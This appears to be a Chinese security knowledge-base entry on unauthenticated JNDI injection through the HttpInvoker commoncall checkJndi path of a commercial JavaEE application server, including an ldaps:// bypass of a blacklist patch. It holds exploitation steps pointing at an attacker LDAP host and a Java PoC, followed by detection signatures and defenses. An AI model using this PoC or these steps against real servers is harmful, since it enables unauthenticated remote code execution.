---
id: web-java-component-appserver-httpinvoker-commoncall-checkjndi-ldaps-jndi
title: 某国产商用 JavaEE 应用服务器 /console/service 未授权 HttpInvoker commonCall 反射调用 InvokedCommonBean.checkJndi 触发 JNDI 注入，补丁只拦 ldap 漏 ldaps
type: scenario
domain: web
path: web/java/component
technique: httpinvoker-commoncall-checkjndi-ldaps-jndi
tags:
- java
- javaee
- middleware
- httpinvoker
- spring
- jndi
- ldap
- ldaps
- blacklist-bypass
- unauth
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1550
  verified_at: '2026-12-25T20:48:03+08:00'
  notes: 已对照原文与截图核对：commoncall 经 ReflectMethodInvoker 反射调用 InvokedCommonBean 的 checkJndi 与 routeToPOJOMethod 补丁漏 ldaps 均一致；ldaps 变体原文未附完整环境实证；原文仅 7.0.4.3 复现环境与后续修复说明，未给受影响区间，affected_versions 已清空。
url: /docs/web/java/component/web-java-component-appserver-httpinvoker-commoncall-checkjndi-ldaps-jndi/
draft: false
kb_aliases:
- HttpInvoker JNDI 注入
- commoncall checkJndi
- InvokedCommonBean checkJndi
- routeToPOJOMethod
- ReflectMethodInvoker
- checkJndi ldap ldaps
- 未授权远程调用 JNDI
- ldaps 黑名单绕过
---

## 一句话结论

该中间件 console 的 `/console/service` 未授权 HttpInvoker 远程调用支持 `methodType=commoncall`：`routeToCall` → `Router.routeToPOJOMethod` → `ReflectMethodInvoker` 以注入的 `InvokedCommonBean` 为 targetBean 反射调用其任意 public 方法。用 `methodName=checkJndi`、参数 `ldap://...` 即可让服务端调用 `com.tongweb.heimdall.common.util.InvokedCommonBean#checkJndi` 发起 JNDI lookup；官方在 `routeToPOJOMethod` 对 String 参数补的黑名单（不允许 ldap 等字符）漏了 `ldaps`，可用 `ldaps://` 绕过（后续版本才修复）。

## 原理

- **入口同 HttpInvoker 远程调用**：`/service` 在 `web.xml` 的 `none-realm-resources`（无 auth-constraint）且 `twoptions.properties` 无 `/service` 权限项 → 容器与应用层鉴权都放行；`HttpInvokerServiceExporter` 的 `service` bean 是 `com.tongweb.common.remotecall.server.HttpInvokerRemoteCall`，`call(RemoteInvocation)` → `routeToCall`。
- **commoncall 分支**：`routeToCall` 按 `invocation.getMethodType()` 分发，`commoncall` → `Router.routeToPOJOMethod(invocation)`。`service-remotecall.xml` 里 `reflectMethodInvoker` bean（`com.tongweb.common.remotecall.invoker.ReflectMethodInvoker`）的 `commonBean` 属性注入了 `invokedCommonBean`（`com.tongweb.heimdall.common.util.InvokedCommonBean`）；`ReflectMethodInvoker#invoke(String, Object[])` 按方法名在 commonBean 上反射调用 public 方法。于是 `InvokedCommonBean` 的全部 public 方法都成了远程可调用面（原文：后续漏洞几乎都来自这里）。
- **checkJndi sink**：`InvokedCommonBean#checkJndi` 对传入 URL 做 JNDI lookup；`checkBasic` 则按参数发起 JDBC 连接（classpath 有 hsql/sqlite 驱动）。
- **请求构造**：外层 `org.springframework.remoting.support.RemoteInvocation(method="call", paramTypes=[com.tongweb.common.remotecall.RemoteInvocation], args=[inner])`；inner 设 `targetBean="COMMONBEAN"`、`methodType=commoncall`、`methodName="checkJndi"`、`arguments={"ldap://..."}`，序列化后 POST `/console/service`。
- **补丁绕过（ldaps）**：官方在 `routeToPOJOMethod` 对 String 参数做字符检查，拒绝含 `ldap` 等字样的值；但检查未覆盖 `ldaps`（`ldaps://` 不含子串 `ldap://`/凭前缀规则漏过），后续版本才修复（原文："但补丁缺少了ldaps，后面的版本中修复了"）。

## 触发条件

- 目标为该商用 JavaEE 应用服务器（7.0.4.3 实测；7.0.4.9_M9 前远程方法调用无 token 鉴权），9060 系统端口 `/console/service` 匿名可达。
- 默认 console 配置中存在 `reflectMethodInvoker`/`invokedCommonBean`（`service-remotecall.xml`）。
- 目标可访问攻击者的 LDAP 服务（出站 389/636 与 DNS）。
- 完成 RCE 还需要目标 JDK 允许 JNDI 远程加载/本地 gadget 链（原文未展开该段）；ldaps 绕过要求 LDAP 服务启用 TLS 且目标信任其证书（原文未给出 ldaps 环境完整利用实证）。

## 利用步骤

1. 确认 `/console/service` 匿名可达（9060，默认虚拟主机 admin）。
2. 构造外层 `RemoteInvocation("call", [RemoteInvocation], [inner])`，inner：`targetBean="COMMONBEAN"`、`methodType=commoncall`、`methodName="checkJndi"`、`arguments={"ldap://<attacker>:1389/xxx"}`。
3. 序列化后 POST 到 `http://<host>:9060/console/service`。
4. 在 LDAP 服务端反连/返回恶意引用，结合目标 JDK/classpath 可用 gadget 完成命令执行（原文只到 lookup 调用与响应，未展开后续利用）。
5. 若目标已打"拦 ldap"补丁，改传 `ldaps://<attacker>:636/xxx`（补丁黑名单漏项）。

## PoC

```java
public static void jndiInject() throws Exception {
    String method = "call";
    Class[] paramTypes = {Class.forName("com.tongweb.common.remotecall.RemoteInvocation")};

    com.tongweb.common.remotecall.RemoteInvocation inner = new com.tongweb.common.remotecall.RemoteInvocation();
    inner.setTargetBean("COMMONBEAN");
    inner.setMethodType(MethodType.commoncall);
    inner.setMethodName("checkJndi");
    inner.setArguments(new Object[]{"ldap://xxx"});

    RemoteInvocation outer = new RemoteInvocation(method, paramTypes, new Object[]{inner});
    ByteArrayOutputStream baos = new ByteArrayOutputStream();
    ObjectOutputStream oos = new ObjectOutputStream(baos);
    oos.writeObject(outer);
    HttpResponse resp = HttpTools.postResponse("http://127.0.0.1:9060/console/service", baos.toByteArray());
    System.out.println(resp.getText());
}
```

原文用该方法实测能调用到 `checkJndi` 并拿到响应；`ldaps` 变体只给出补丁对比判断，未附完整环境验证。

## 变体与关联

- **同族 commoncall 方法**：`checkBasic`（JDBC 连接，hsql/sqlite 驱动可被利用，原文未给完整 URL 利用 PoC）、`getServerInfo`（版本泄露，见 [[web-java-component-appserver-notinrealm-location-serverinfo-disclosure]]）。
- **MBean 路线**：`methodType=invoke/setAttribute/getAttribute/setAttributes` 走 `routeToMBeanInvoke` 等，见 [[web-java-component-appserver-httpinvoker-mbean-accesslog-jsp-webshell]]。
- **ldaps 黑名单绕过同型**：[[web-java-rce-ruoyi-472-joberror-ldaps-jndidatasourcelookup]]（另一产品的 ldap 字面量检查漏 ldaps）。
- **边界**：7.0.4.9_M9 加 token 鉴权与 MBean 白名单后入口不再匿名可用；高版本 JDK 默认禁用远程 codebase，需依赖本地 gadget 链。

## 检测与防御

- 检测：`/console/service` 匿名 POST 的序列化流含 `com.tongweb.common.remotecall.RemoteInvocation`、`COMMONBEAN`、`checkJndi`、`ldap://`/`ldaps://`；目标对 389/636 的出站连接与 DNS 请求；`NamingManager`/JNDI 相关异常栈。
- 防御：升级（token 鉴权、MBean 白名单）；限制 9060 来源；下线 `/service` 或补 auth-constraint/权限项；出站限制 LDAP/RMI；`routeToPOJOMethod` 参数过滤补全 `ldaps` 并改为方法/参数白名单；JDK 升级并禁用远程 codebase。
